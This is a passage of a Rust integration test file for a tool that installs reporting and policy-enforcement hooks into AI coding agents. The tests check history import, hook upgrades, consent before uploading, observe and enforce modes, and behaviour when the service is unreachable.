    let rejected = run().unwrap();
    assert_eq!(rejected.spans_rejected, 1);
    assert_eq!(rejected.spans_accepted, 2);
    assert_eq!(rejected.spans_created, Some(2));
    assert_eq!(rejected.spans_replayed, Some(0));
    assert_eq!(rejected.spans_unverified, 0);
    assert!(
        !home
            .path()
            .join(".gentrail/history-import-state.json")
            .exists()
    );

    server.queue_trace_response("500 Internal Server Error", &[], "{}");
    server.queue_trace_response(
        "200 OK",
        &[
            ("gentrail-accepted-spans", "3"),
            ("gentrail-created-spans", "1"),
            ("gentrail-replayed-spans", "2"),
        ],
        "{}",
    );
    let rep = run().unwrap();
    assert_eq!(rep.retries, 1);
    assert_eq!(rep.spans_submitted, 3);
    assert_eq!(rep.spans_accepted, 3);
    assert_eq!(rep.spans_created, Some(1));
    assert_eq!(rep.spans_replayed, Some(2));
    assert_eq!(rep.spans_rejected, 0);
    assert_eq!(run().unwrap().sessions_skipped_resumed, 1);

    let state = home.path().join(".gentrail/history-import-state.json");
    let before = fs::read_to_string(&state).unwrap();
    assert!(!before.contains("synthetic-receipts"));
    let preview = ImportOptions {
        reset_cursor: true,
        dry_run: true,
        ..opts.clone()
    };
    let dry = import_history_with_options(home.path(), Agent::Omp, &preview, None).unwrap();
    assert_eq!(dry.sessions_found, 1);
    assert_eq!(dry.spans_submitted, 0);
    assert_eq!(fs::read_to_string(&state).unwrap(), before);

    // User A's checkpoint cannot silence uploads when another user connects.
    let mut other = conn;
    other.api_key = "another-credential".to_string();
    other.save(home.path()).unwrap();
    assert!(run().unwrap_err().contains("401"));
}

#[test]
fn interrupted_stream_unblocks_scanner_and_preserves_acknowledged_sessions() {
    let home = tempfile::tempdir().unwrap();
    let dir = home.path().join(".omp/agent/sessions");
    for i in 0..40 {
        write_omp_session(&dir, &format!("{i:03}.jsonl"), &format!("s{i}"), "echo ok");
    }
    let server = MockServer::start("synthetic-stream", "allow");
    Connection::new(
        Agent::Omp,
        &server.addr,
        "synthetic-stream",
        None,
        WhenUnreachable::Allow,
    )
    .unwrap()
    .save(home.path())
    .unwrap();
    let opts = ImportOptions {
        window_days: None,
        batch_spans: 3,
        concurrency: 1,
        max_retries: 0,
        ..ImportOptions::default()
    };
    server.queue_trace_response("200 OK", &[("Gentrail-Accepted-Spans", "3")], "{}");
    server.queue_trace_response("403 Forbidden", &[], "{}");
    let error = import_history_with_options(home.path(), Agent::Omp, &opts, None).unwrap_err();
    assert!(error.contains("403"));
    let scanning = AtomicBool::new(false);
    let rep = import_history_with_options(
        home.path(),
        Agent::Omp,
        &opts,
        Some(&|p| {
            if p.batches_completed > 0 && p.batches_total == 0 {
                scanning.store(true, Ordering::Relaxed);
            }
        }),
    )
    .unwrap();
    assert!(scanning.load(Ordering::Relaxed));
    assert_eq!(rep.sessions_skipped_resumed, 1);
    assert_eq!(rep.spans_created, Some(39 * 3));
    assert_eq!(rep.spans_accepted, 39 * 3);
}

#[cfg(unix)]
fn isolated_command(program: &str, home: &std::path::Path) -> Command {
    let mut command = Command::new(program);
    command
        .env_clear()
        .current_dir(home)
        .env("HOME", home)
        .env("TMPDIR", std::env::temp_dir())
        .env("PATH", std::env::var_os("PATH").unwrap_or_default())
        .env("GENTRAIL_CREDSTORE", "file");
    command
}

#[cfg(unix)]
#[test]
fn hosted_hooks_respect_custom_agent_directories_unless_home_is_explicit() {
    let server = MockServer::start("synthetic-config", "allow");
    for (agent, variable, file, default) in [
        (
            Agent::Claude,
            "CLAUDE_CONFIG_DIR",
            "settings.json",
            ".claude",
        ),
        (Agent::Codex, "CODEX_HOME", "hooks.json", ".codex"),
        (
            Agent::Pi,
            "PI_CODING_AGENT_DIR",
            "extensions/gentrail-local-user.js",
            ".pi/agent",
        ),
        (
            Agent::Omp,
            "PI_CODING_AGENT_DIR",
            "extensions/gentrail-local-user.js",
            ".omp/agent",
        ),
    ] {
        let temp = tempfile::tempdir().unwrap();
        let home = temp.path().canonicalize().unwrap();
        let custom = home.join("custom");
        let run = |args: &[&str], explicit: bool| {
            let mut cmd = isolated_command(support::gentrail_bin(), &home);
            cmd.env(variable, &custom)
                .args(args)
                .args(["--agent", agent.name()]);
            if explicit {
                cmd.arg("--home").arg(&home);
            }
            let output = cmd.output().unwrap();
            assert!(
                output.status.success(),
                "{}",
                String::from_utf8_lossy(&output.stderr)
            );
            String::from_utf8(output.stdout).unwrap()
        };
        // The status line is only mentioned, because it is for the person to change.
        let hint = "gentrail status-line install";
        let connected = run(
            &[
                "saas",
                "connect",
                "--url",
                &server.addr,
                "--api-key",
                "synthetic-config",
            ],
            false,
        );
        assert_eq!(connected.contains(hint), agent == Agent::Claude);
        assert!(!custom.exists());
        let set_up = run(&["setup", "--mode", "observe", "--import", "no"], false);
        assert_eq!(set_up.contains(hint), agent == Agent::Claude);
        assert!(!home.join(default).exists());
        let custom_config = fs::read_to_string(custom.join(file)).unwrap();
        assert!(custom_config.contains("--agent"));
        assert!(!custom_config.contains("synthetic-config"));
        assert!(!custom_config.contains("statusLine"));
        assert!(run(&["saas", "status"], false).contains("configured (observe)"));
        assert!(run(&["saas", "status"], true).contains("not installed"));
        run(&["setup", "--mode", "enforce", "--import", "no"], true);
        assert!(home.join(default).join(file).is_file());
        assert!(run(&["saas", "status"], true).contains("configured (enforce)"));
        assert_eq!(
            fs::read_to_string(custom.join(file)).unwrap(),
            custom_config
        );
        run(&["hooks", "remove"], true);
        assert!(run(&["saas", "status"], false).contains("configured (observe)"));
        run(&["hooks", "remove"], false);
        assert!(run(&["saas", "status"], false).contains("not installed"));
    }
    assert!(server.received_otlp.lock().unwrap().is_empty());
}

/// Extensions exactly as official releases wrote them. v0.8.5 only checked calls
/// on this machine, even after its own setup had connected an account.
#[cfg(unix)]
#[test]
fn hooks_left_by_an_older_release_name_the_command_that_restores_reporting() {
    let releases: std::collections::BTreeMap<String, Vec<String>> =
        serde_json::from_str(include_str!("fixtures/omp_extensions.json")).unwrap();
    let extension = |release: &str| releases[release].join("\n") + "\n";
    let local = extension("0.8.5");
    let connected = extension("0.8.10");
    let without_usage = extension("0.8.12");
    let misses_last = extension("b658e85");
    let without_sizes = extension("0.8.13");
    let observing = local
        .replace("\"enforce\",\"--home\"", "\"observe\",\"--home\"")
        .replace("\"enforce\":true", "\"enforce\":false");
    for (released, mode, reports) in [
        (local, "enforce", false),
        (observing, "observe", false),
        (connected, "observe", true),
        (without_usage, "enforce", true),
        (misses_last, "enforce", true),
        (without_sizes, "enforce", true),
    ] {
        let has_usage = released.contains("message_end");
        let piped = released.contains("child.stdin.end");
        let temp = tempfile::tempdir().unwrap();
        let home = temp.path().canonicalize().unwrap();
        let run = |args: &[&str]| {
            let output = isolated_command(support::gentrail_bin(), &home)
                .args(args)
                .output()
                .unwrap();
            assert!(output.status.success(), "{args:?}: {output:?}");
            String::from_utf8(output.stdout).unwrap()
        };
        let status = |args: &[&str]| -> Value {
            let output = run(&[&["hooks", "status", "--agent", "omp"], args].concat());
            serde_json::from_str::<Value>(&output).unwrap()[0].take()
        };
        let live_reporting = |args: &[&str]| -> Vec<Value> {
            let report: Value =
                serde_json::from_str(&run(&[&["doctor", "--json"], args].concat())).unwrap();
            let checks = report["checks"].as_array().unwrap().iter();
            checks
                .filter(|check| check["id"] == "live_reporting" && check["status"] == "warn")
                .cloned()
                .collect()
        };
        let extension = home.join(".omp/agent/extensions/gentrail-local-user.js");
        fs::create_dir_all(extension.parent().unwrap()).unwrap();
        let installed = released
            .replace("{HOME}", home.to_str().unwrap())
            .replace("{EXECUTABLE}", support::gentrail_bin());
        fs::write(&extension, &installed).unwrap();
        let rules = home.join(".config/gentrail/rules.json");
        fs::create_dir_all(rules.parent().unwrap()).unwrap();
        fs::write(&rules, r#"{"rules":[]}"#).unwrap();

        // Without an account there is nothing to report to.
        let offline = status(&[]);
        assert_eq!(offline["state"], "configured");
        assert_eq!(offline["outdated"], true);
        assert_eq!(offline["warning"], Value::Null);
        assert!(live_reporting(&[]).is_empty());

        let server = MockServer::start("synthetic-upgrade", "allow");
        Connection::new(
            Agent::Omp,
            &server.addr,
            "synthetic-upgrade",
            None,
            WhenUnreachable::Block,
        )
        .unwrap()
        .save(&home)
        .unwrap();
        let fix = format!("gentrail setup --agent omp --mode {mode} --import no");
        let row = status(&[]);
        assert_eq!(row["mode"], mode);
        assert_eq!(row["saas"] == true, reports);
        assert_eq!(row["fix_command"], fix.as_str());
        let warning = row["warning"].as_str().unwrap();
        assert!(warning.contains("Restart omp"), "{warning}");
        assert_eq!(warning.contains("does not report live"), !reports);
        assert_eq!(warning.contains("works, but"), reports);
        assert_eq!(warning.contains("not token usage"), reports && !has_usage);
        assert_eq!(warning.contains("can miss the last response"), piped);
        assert_eq!(warning.contains("how large"), has_usage && !piped);
        assert_eq!(
            status(&["--home", home.to_str().unwrap()])["fix_command"],
            format!("{fix} --home '{}'", home.display())
        );
        assert!(run(&["saas", "status"]).contains(&format!("fix: {fix}\n")));
        let checks = live_reporting(&[]);
        assert_eq!(checks.len(), 1);
        assert_eq!(checks[0]["status"], "warn");
        assert_eq!(checks[0]["fix_command"], fix.as_str());
        // Looking never changes the hook.
        assert_eq!(fs::read_to_string(&extension).unwrap(), installed);

        // A person's own changes are never replaced.
        let edited = installed.replace("Blocked by Gentrail policy", "Blocked by my policy");
        assert_ne!(edited, installed);
        fs::write(&extension, &edited).unwrap();
        assert_eq!(status(&[])["state"], "modified");
        let refused = isolated_command(support::gentrail_bin(), &home)
            .args(["setup", "--agent", "omp", "--import", "no"])
            .output()
            .unwrap();
        assert!(!refused.status.success(), "{refused:?}");
        assert_eq!(fs::read_to_string(&extension).unwrap(), edited);
        fs::write(&extension, &installed).unwrap();

        // Leaving out the mode keeps the installed one.
        let setup = run(&["setup", "--agent", "omp", "--import", "no"]);
        assert!(setup.contains(&format!("({mode} mode, user scope)")));
        assert!(setup.contains("Restart omp"), "{setup}");
        assert_eq!(
            setup.contains("Kept the installed observe mode."),
            mode == "observe"
        );
        let row = status(&[]);
        assert_eq!((&row["mode"], &row["saas"]), (&json!(mode), &json!(true)));
        assert_eq!(row["outdated"], Value::Null);
        assert_eq!(row["warning"], Value::Null);
        assert!(live_reporting(&[]).is_empty());
        assert_eq!(fs::read_to_string(&rules).unwrap(), r#"{"rules":[]}"#);
        let saved = Connection::load(&home, Agent::Omp).unwrap().unwrap();
        assert_eq!(saved.when_unreachable, WhenUnreachable::Block);
        let upgraded = fs::read_to_string(&extension).unwrap();
        assert!(upgraded.contains("message_end"));
        // The printed command and a plain setup agree.
        fs::write(&extension, &installed).unwrap();
        run(&fix.split(' ').skip(1).collect::<Vec<_>>());
        assert_eq!(fs::read_to_string(&extension).unwrap(), upgraded);
        run(&[
            "setup", "--agent", "omp", "--import", "no", "--mode", "enforce",
        ]);
        assert_eq!(status(&[])["mode"], "enforce");

        // A connected project hook already covers a local hook for every project.
        if !reports {
            fs::create_dir(home.join(".git")).unwrap();
            fs::write(&extension, &installed).unwrap();
            assert_eq!(live_reporting(&["--scope", "repo"]).len(), 1);
            run(&[
                "setup", "--agent", "omp", "--import", "no", "--scope", "repo",
            ]);
            assert!(live_reporting(&["--scope", "repo"]).is_empty());
        }
    }
}

#[cfg(unix)]
#[test]
fn every_connection_step_leads_to_a_check_that_shows_reporting_and_enforcement() {
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path().canonicalize().unwrap();
    let server = MockServer::start("synthetic-login", "login");
    let run = |args: &[&str]| {
        let output = isolated_command(support::gentrail_bin(), &home)
            .args(args)
            .output()
            .unwrap();
        (
            output.status.code().unwrap(),
            String::from_utf8(output.stdout).unwrap(),
        )
    };
    let help = run(&["--help"]).1;
    assert!(help.contains("\n  gentrail doctor [--online]"), "{help}");
    let step = "Check live reporting and enforcement with: gentrail doctor --online\n";
    let doctor = |args: &[&str], id: &str| -> Value {
        let (_, report) = run(&[&["doctor", "--json"], args].concat());
        let report: Value = serde_json::from_str(&report).unwrap();
        let mut checks = report["checks"].as_array().unwrap().iter();
        checks
            .find(|check| check["id"] == id)
            .cloned()
            .unwrap_or_default()
    };
    // Without an account there is nothing to report to.
    assert_eq!(doctor(&[], "live_reporting"), Value::Null);

    // Signing in reports and enforces nothing by itself. Nothing may claim it does.
    let login = [
        "saas",
        "login",
        "--agent",
        "omp",
        "--url",
        server.addr.as_str(),
    ];
    let (code, out) = run(&login);
    assert_eq!(code, 0);
    assert!(out.ends_with(step), "{out}");
    let missing = doctor(&[], "live_reporting");
    assert_eq!(missing["status"], "warn");
    let text = missing["summary"].as_str().unwrap();
    assert!(
        text.contains("Live reporting and enforcement are off"),
        "{text}"
    );

    // The printed command turns reporting on and leaves enforcement off.
    let fix = missing["fix_command"].as_str().unwrap();
    assert_eq!(fix, "gentrail setup --agent omp --mode observe --import no");
    let (code, out) = run(&fix.split(' ').skip(1).collect::<Vec<_>>());
    assert_eq!(code, 0);
    assert!(out.contains(step), "{out}");
    assert!(out.ends_with("gentrail setup status: complete\n"));
    let observed = doctor(&["--online"], "live_reporting");
    assert_eq!(observed["status"], "ok");
    let text = observed["summary"].as_str().unwrap();
    assert!(
        text.contains("live reporting is on. The user hook is in observe mode, so it does not enforce policies."),
        "{text}"
    );
    assert!(text.contains("Restart omp"), "{text}");
    run(&[
        "setup", "--agent", "omp", "--mode", "enforce", "--import", "no",
    ]);
    let enforced = doctor(&["--online"], "live_reporting");
    let text = enforced["summary"].as_str().unwrap();
    assert!(
        text.contains(
            "The user hook is in enforce mode, so it applies your policies if you have any."
        ),
        "{text}"
    );
    assert_eq!(doctor(&["--online"], "saas")["status"], "ok");
    // The check itself never adds activity to the account.
    assert!(server.take_otlp().is_empty());

    // An edited hook proves nothing in either direction.
    let extension = home.join(".omp/agent/extensions/gentrail-local-user.js");
    let installed = fs::read_to_string(&extension).unwrap();
    fs::write(&extension, installed.replacen("--agent", "--other", 1)).unwrap();
    let edited = doctor(&[], "live_reporting");
    assert_eq!(edited["status"], "warn");
    assert!(
        edited["summary"]
            .as_str()
            .unwrap()
            .contains("cannot be confirmed")
    );
    fs::write(&extension, installed).unwrap();

    // A collector that refuses the key is a failure even when sign-in works.
    let mut conn = Connection::load(&home, Agent::Omp).unwrap().unwrap();
    let other = MockServer::start("another-key", "allow");
    conn.ingest_endpoint = Some(format!("{}/v1/traces", other.addr));
    conn.save(&home).unwrap();
    assert_eq!(run(&["doctor", "--online"]).0, 2);
    let refused = doctor(&["--online"], "saas");
    assert_eq!(refused["status"], "error");
    assert_eq!(
        refused["fix_command"],
        format!("gentrail saas login --agent omp --url {}", server.addr)
    );
    // Signing in again would not help when nothing answers.
    let closed = TcpListener::bind("127.0.0.1:0")
        .unwrap()
        .local_addr()
        .unwrap();
    conn.ingest_endpoint = Some(format!("http://{closed}/v1/traces"));
    conn.save(&home).unwrap();
    let silent = doctor(&["--online"], "saas");
    assert_eq!(silent["status"], "error");
    assert_eq!(silent["fix_command"], Value::Null);
}

#[cfg(unix)]
#[test]
fn setup_opts_in_per_harness_and_never_claims_an_uninstalled_hook() {
    for (agent, filename) in [
        (Agent::Claude, ".claude/settings.json"),
        (Agent::Codex, ".codex/hooks.json"),
        (Agent::Pi, ".pi/agent/extensions/gentrail-local-user.js"),
        (Agent::Omp, ".omp/agent/extensions/gentrail-local-user.js"),
        (Agent::Agy, ".gemini/config/hooks.json"),
    ] {
        let temp = tempfile::tempdir().unwrap();
        let home = temp.path().canonicalize().unwrap();
        let run = |args: &[&str]| {
            Command::new(support::gentrail_bin())
                .env("HOME", &home)
                .env("GENTRAIL_CREDSTORE", "file")
                .current_dir(&home)
                .args(args)
                .args(["--agent", agent.name(), "--home"])
                .arg(&home)
                .output()
                .unwrap()
        };
        let server = MockServer::start("synthetic-local", "allow");
        let conn = Connection::new(
            agent,
            &server.addr,
            "synthetic-local",
            None,
            WhenUnreachable::Allow,
        )
        .unwrap();
        conn.save(&home).unwrap();
        let file = home.join(filename);

        // A credential is not consent to start uploading from local hooks.
        assert!(
            run(&["hooks", "install", "--mode", "enforce"])
                .status
                .success()
        );
        let original = fs::read_to_string(&file).unwrap();
        assert!(!original.contains("--agent"));
        let local = run(&["saas", "status"]);
        assert!(String::from_utf8_lossy(&local.stdout).contains("SaaS user hook: local only"));
        assert!(
            !run(&["setup", "--url", "http://127.0.0.1:1"])
                .status
                .success()
        );
        assert_eq!(fs::read_to_string(&file).unwrap(), original);

        if matches!(agent, Agent::Pi | Agent::Omp) {
            // Migrate a pristine extension generated before call IDs were added.
            let legacy = original
                .replace(
                    "tool_use_id: event.toolCallId ?? event.tool_call_id ?? event.toolUseId, ",
                    "",
                )
                .replace("configuration.timeout ?? 1500", "1500");
            fs::write(&file, legacy).unwrap();
        }
        let setup = run(&["setup", "--url", &server.addr, "--import", "no"]);
        assert!(
            setup.status.success(),
            "setup {}: {}",
            agent.name(),
            String::from_utf8_lossy(&setup.stderr)
        );
        let generated = fs::read_to_string(&file).unwrap();
        assert!(generated.contains("--agent"));
        assert!(!generated.contains("synthetic-local"));
        let status: Value = serde_json::from_slice(&run(&["hooks", "status"]).stdout).unwrap();
        assert_eq!(status[0]["state"], "configured");
        assert_eq!(status[0]["saas"], true);
        assert_eq!(status[0]["mode"], "enforce");
        let omitted = run(&["setup"]);
        assert!(omitted.status.success());
        assert!(
            String::from_utf8_lossy(&omitted.stdout).ends_with("gentrail setup status: complete\n")
        );
        assert_eq!(fs::read_to_string(&file).unwrap(), generated);

        let edited = generated.replacen("--agent", "--other", 1);
        fs::write(&file, &edited).unwrap();
        let failed = run(&["setup"]);
        assert!(!failed.status.success());
        assert!(failed.stdout.is_empty());
        assert!(
            String::from_utf8_lossy(&failed.stderr).ends_with("gentrail setup status: failed\n")
        );
        assert_eq!(fs::read_to_string(&file).unwrap(), edited);
        fs::write(&file, generated).unwrap();
        assert!(run(&["hooks", "remove"]).status.success());
        assert!(
            String::from_utf8_lossy(&run(&["saas", "status"]).stdout)
                .contains("SaaS user hook: not installed")
        );
    }
}

#[cfg(unix)]
#[test]
fn hooks_install_keeps_a_connection_until_the_hook_is_removed() {
    for (agent, filename) in [
        (Agent::Claude, ".claude/settings.json"),
        (Agent::Codex, ".codex/hooks.json"),
        (Agent::Pi, ".pi/agent/extensions/gentrail-local-user.js"),
        (Agent::Omp, ".omp/agent/extensions/gentrail-local-user.js"),
        (Agent::Agy, ".gemini/config/hooks.json"),
    ] {
        let temp = tempfile::tempdir().unwrap();
        let home = temp.path().canonicalize().unwrap();
        let run = |args: &[&str]| {
            let output = isolated_command(support::gentrail_bin(), &home)
                .args(args)
                .output()
                .unwrap();
            assert!(output.status.success(), "{args:?}: {output:?}");
            String::from_utf8(output.stdout).unwrap()
        };
        let rows = |args: &[&str]| -> Vec<Value> { serde_json::from_str(&run(args)).unwrap() };
        let name = agent.name();
        let file = home.join(filename);
        let server = MockServer::start("synthetic-keep", "allow");
        let setup = |mode: &str| {
            run(&[
                "setup",
                "--agent",
                name,
                "--url",
                &server.addr,
                "--mode",
                mode,
                "--import",
                "no",
            ]);
            fs::read_to_string(&file).unwrap()
        };
        Connection::new(
            agent,
            &server.addr,
            "synthetic-keep",
            None,
            WhenUnreachable::Allow,
        )
        .unwrap()
        .save(&home)
        .unwrap();

        // Reinstalling or changing the mode writes what a setup in that mode would.
        let observing = setup("observe");
        let enforcing = setup("enforce");
        assert_ne!(observing, enforcing);
        for (mode, expected) in [
            ("enforce", &enforcing),
            ("observe", &observing),
            ("enforce", &enforcing),
        ] {
            let row = &rows(&["hooks", "install", "--agent", name, "--mode", mode])[0];
            assert_eq!(row["saas"], true, "{name} {mode}");
            assert_eq!(row["mode"], mode);
            assert_eq!(row["warning"], Value::Null);
            assert_eq!(&fs::read_to_string(&file).unwrap(), expected);
            assert_eq!(&rows(&["hooks", "status", "--agent", name])[0], row);
        }

        // Installing every agent connects none of the others.
        for command in ["install", "status"] {
            for row in rows(&["hooks", command, "--agent", "all", "--mode", "observe"]) {
                assert_eq!(row["state"], "configured");
                assert_eq!(row["mode"], "observe");
                assert_eq!(row["saas"] == true, row["agent"] == name, "{name}: {row}");
            }
        }

        // Removing the hook ends the connection. The saved account does not renew it.
        run(&["hooks", "remove", "--agent", name]);
        let row = &rows(&["hooks", "status", "--agent", name])[0];
        assert_eq!(
            (&row["state"], &row["saas"]),
            (&json!("absent"), &json!(null))
        );
        run(&["hooks", "install", "--agent", name, "--mode", "enforce"]);
        assert!(!fs::read_to_string(&file).unwrap().contains("--agent"));
        assert!(run(&["saas", "status"]).contains("SaaS user hook: local only"));
    }
}

#[cfg(unix)]
#[test]
fn setup_keeps_history_opt_in_and_scoped_and_reports_the_servers_receipt() {
    let server = MockServer::start("synthetic-scope", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path().canonicalize().unwrap();
    let project = home.join("project");
    fs::create_dir_all(project.join(".git")).unwrap();
    let history = home.join(".omp/agent/sessions");
    for (id, cwd) in [("included", &project), ("unrelated", &home)] {
        let name = format!("{id}.jsonl");
        write_omp_session(&history, &name, id, id);
        let now = (chrono::DateTime::<chrono::Utc>::from(std::time::SystemTime::now())
            - chrono::Duration::seconds(3))
        .to_rfc3339();
        let input = fs::read_to_string(history.join(&name))
            .unwrap()
            .replace("/tmp/demo", cwd.to_str().unwrap())
            .replace("2026-01-10T00:01:00Z", &now);
        fs::write(history.join(&name), input).unwrap();
    }
    Connection::new(
        Agent::Omp,
        &server.addr,
        "synthetic-scope",
        None,
        WhenUnreachable::Allow,
    )
    .unwrap()
    .save(&home)
    .unwrap();
    let run = |args: &[&str]| {
        Command::new(support::gentrail_bin())
            .env("HOME", &home)
            .env("GENTRAIL_CREDSTORE", "file")
            .current_dir(&project)
            .args(args)
            .args(["--agent", "omp", "--home"])
            .arg(&home)
            .output()
            .unwrap()
    };
    for invalid in [
        vec!["setup", "--import", "true"],
        vec!["setup", "--import", "no", "--import", "yes"],
        vec!["setup", "--mode", "on"],
        vec!["setup", "--scope", "unknown"],
        vec!["setup", "--scope", "dir", "--scope", "user"],
        vec!["setup", "--api-key", "unsupported"],
    ] {
        let failed = run(&invalid);
        assert!(!failed.status.success());
        assert!(
            String::from_utf8_lossy(&failed.stderr).ends_with("gentrail setup status: failed\n")
        );
    }
    assert!(!home.join(".omp/agent/extensions").exists());

    // A malformed cursor would refuse a read. --import no must not open it.
    let cursor = home.join(".gentrail/history-import-state.json");
    fs::create_dir_all(&cursor).unwrap();
    let setup = |args: &[&str]| {
        let result = run(&[&["setup", "--scope", "dir", "--mode", "observe"][..], args].concat());
        (
            result.status.success(),
            String::from_utf8(result.stdout).unwrap(),
            String::from_utf8(result.stderr).unwrap(),
        )
    };
    let (ok, out, err) = setup(&["--import", "no"]);
    assert!(ok, "{err}");
    assert!(out.contains("observe mode, dir scope"));
    assert!(out.ends_with("gentrail setup status: complete\n"));
    assert!(
        project
            .join(".omp/extensions/gentrail-local-dir.js")
            .exists()
    );
    assert!(!home.join(".omp/agent/extensions").exists());
    fs::remove_dir(&cursor).unwrap();

    let (ok, out, err) = setup(&[]);
    assert!(ok, "{err}");
    assert!(out.contains("Sessions found: 1 · Tool calls: 1"), "{out}");
    assert!(out.ends_with("gentrail setup status: needs-import-answer\n"));
    for scope in ["dir", "repo"] {
        let preview = run(&["history-import", "--dry-run", "--scope", scope, "--json"]);
        assert!(preview.status.success());
        let json: Value = serde_json::from_slice(&preview.stdout).unwrap();
        assert_eq!(json["sessions_found"], 1);
    }
    assert!(!cursor.exists());
    assert!(server.received_otlp.lock().unwrap().is_empty());
    server.queue_trace_response("200 OK", &[], "{}");
    let (ok, out, err) = setup(&["--import", "yes"]);
    assert!(!ok);
    assert!(out.contains("3 unverified"));
    assert!(err.ends_with("gentrail setup status: failed\n"));
    server.queue_trace_response(
        "200 OK",
        &[("Gentrail-Accepted-Spans", "2")],
        r#"{"partialSuccess":{"rejectedSpans":"1"}}"#,
    );
    let (ok, out, _) = setup(&["--import", "yes"]);
    assert!(!ok);
    assert!(out.ends_with("gentrail setup status: import-partial\n"));
    let (ok, out, err) = setup(&["--import", "yes"]);
    assert!(ok, "{err}");
    assert!(out.contains("3 submitted, 3 accepted, 0 rejected"));
    assert!(out.ends_with("gentrail setup status: complete\n"));
    let (ok, out, err) = setup(&["--import", "yes"]);
    assert!(ok, "{err}");
    assert!(out.contains("Sessions resumed: 1"));
    let captured = server.received_otlp.lock().unwrap();
    assert_eq!(captured.len(), 3);
    for req in captured.iter() {
        assert!(req.to_string().contains("included"));
        assert!(!req.to_string().contains("unrelated"));
    }
}

#[cfg(unix)]
#[test]
fn observed_project_hook_only_reports_results_and_never_enforces() {
    let server = MockServer::start("synthetic-observe", "block");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path().canonicalize().unwrap();
    let project = home.join("project");
    fs::create_dir_all(project.join(".git")).unwrap();
    Connection::new(
        Agent::Omp,
        &server.addr,
        "synthetic-observe",
        None,
        WhenUnreachable::Block,
    )
    .unwrap()
    .save(&home)
    .unwrap();
    let run = |args: &[&str]| {
        Command::new(support::gentrail_bin())
            .env("HOME", &home)
            .env("GENTRAIL_CREDSTORE", "file")
            .current_dir(&project)
            .args(args)
            .args(["--scope", "repo", "--agent", "omp", "--home"])
            .arg(&home)
            .output()
            .unwrap()
    };
    let installed = run(&["setup", "--mode", "observe", "--import", "no"]);
    assert!(
        installed.status.success(),
        "{}",
        String::from_utf8_lossy(&installed.stderr)
    );
    let status: Value = serde_json::from_slice(&run(&["hooks", "status"]).stdout).unwrap();
    assert_eq!(status[0]["mode"], "observe");
    assert_eq!(status[0]["saas"], true);
    if !isolated_command("node", &home)
        .arg("--version")
        .output()
        .is_ok_and(|out| out.status.success())
    {
        return;
    }
    let script = r#"
        import {readFileSync} from "node:fs";
        const source = readFileSync(".omp/extensions/gentrail-local-repo.js");
        const extension = await import("data:text/javascript;base64," + source.toString("base64"));
        const handlers = {};
        extension.default({on(name, handler) { handlers[name] = handler; }});
        const ctx = {sessionManager:{getSessionId:()=>"observed-session"}};
        const event = {toolName:"bash", toolCallId:"observed-call", input:{command:"echo ok"}};
        if (await handlers.tool_call(event,ctx)) throw new Error("observed call was affected");
        await handlers.tool_result({...event,isError:true,content:"PRIVATE_RESULT"},ctx);
    "#;
    let out = isolated_command("node", &home)
        .current_dir(&project)
        .args(["--input-type=module", "-e", script])
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(server.decisions.lock().unwrap().is_empty());
    let reports = server.received_otlp.lock().unwrap();
    assert_eq!(reports.len(), 1);
    let spans = reports[0]["resourceSpans"][0]["scopeSpans"][0]["spans"]
        .as_array()
        .unwrap();
    assert_eq!(spans.len(), 2);
    assert!(reports[0].to_string().contains("observed-call"));
    assert!(!reports[0].to_string().contains("PRIVATE_RESULT"));
}

#[test]
fn setup_rejects_empty_or_unbound_access_and_missing_hook_permissions() {
    for mode in ["empty-access", "missing-grants", "unbound", "native"] {
        let server = MockServer::start("synthetic-grants", mode);
        let conn = Connection::new(
            Agent::Omp,
            &server.addr,
            "synthetic-grants",
            None,
            WhenUnreachable::Allow,
        )
        .unwrap();
        // The native key belongs to a different bound agent here.
        assert!(verify_access(&conn).is_err(), "{mode}");
    }
}

#[test]
fn admission_requires_matching_request_origin_and_consumed_reservation() {
    let req = DecideRequest {
        event_type: "tool_call".into(),
        tool_name: "bash".into(),
        tool_id: String::new(),
        tool_args: json!({"command":"echo ok"}),
        agent_id: "gentrail-omp".into(),
        invocation_id: "a".repeat(32),
        request_id: "b".repeat(64),
    };
    for (mode, exchanges) in [
        ("native", 2),
        ("foreign-link", 0),
        ("wrong-id", 0),
        ("missing-admission", 0),
        ("mismatch", 2),
        ("gate", 0),
    ] {
        let server = MockServer::start("synthetic-key", mode);
        let conn = Connection::new(
            Agent::Omp,
            &server.addr,
            "synthetic-key",
            None,
            WhenUnreachable::Allow,
        )
        .unwrap();
        let response = decide(&conn, &req).unwrap();
        assert_eq!(
            response.parsed_decision(),
            if mode == "native" {
                Decision::Allow
            } else {
                Decision::Block
            },
            "{mode}"
        );
        if response.rule == "admission-unconfirmed" {
            assert_eq!(response.outcome, "unavailable");
        }
        assert_eq!(
            server.admissions.load(Ordering::Acquire),
            exchanges,
            "{mode}"
        );
    }
}

#[test]
fn a_later_step_without_an_answer_follows_the_unreachable_setting() {
    let req = DecideRequest {
        event_type: "tool_call".into(),
        tool_name: "bash".into(),
        tool_id: String::new(),
        tool_args: json!({"command":"echo ok"}),
        agent_id: "gentrail-omp".into(),
        invocation_id: "a".repeat(32),
        request_id: "b".repeat(64),
    };
    let check = |mode: &'static str, policy| {
        let server = MockServer::start("synthetic-key", mode);
        let conn =
            Connection::new(Agent::Omp, &server.addr, "synthetic-key", None, policy).unwrap();
        let response = decide(&conn, &req).unwrap();
        // One attempt for each step. An interrupted consumption is not repeated.
        let steps = if mode.contains("consume") { 2 } else { 1 };
        assert_eq!(server.admissions.load(Ordering::Acquire), steps, "{mode}");
        assert_eq!(response.outcome, "unavailable", "{mode}");
        response
    };
    for mode in [
        "allow reserve closed",
        "allow reserve 503",
        "allow reserve 429",
        "allow reserve quota_unavailable",
        "allow consume closed",
        "allow consume 503",
        "allow consume 429",
        "allow consume quota_unavailable",
    ] {
        let allowed = check(mode, WhenUnreachable::Allow);
        assert_eq!(allowed.parsed_decision(), Decision::Allow, "{mode}");
        assert_eq!(allowed.rule, "unreachable-allow", "{mode}");
        let blocked = check(mode, WhenUnreachable::Block);
        assert_eq!(blocked.parsed_decision(), Decision::Block, "{mode}");
        assert_eq!(blocked.rule, "admission-unconfirmed", "{mode}");
    }
    // A rule that only records follows the same steps as one that allows.
    let recorded = check("log consume 503", WhenUnreachable::Allow);
    assert_eq!(recorded.parsed_decision(), Decision::Allow);
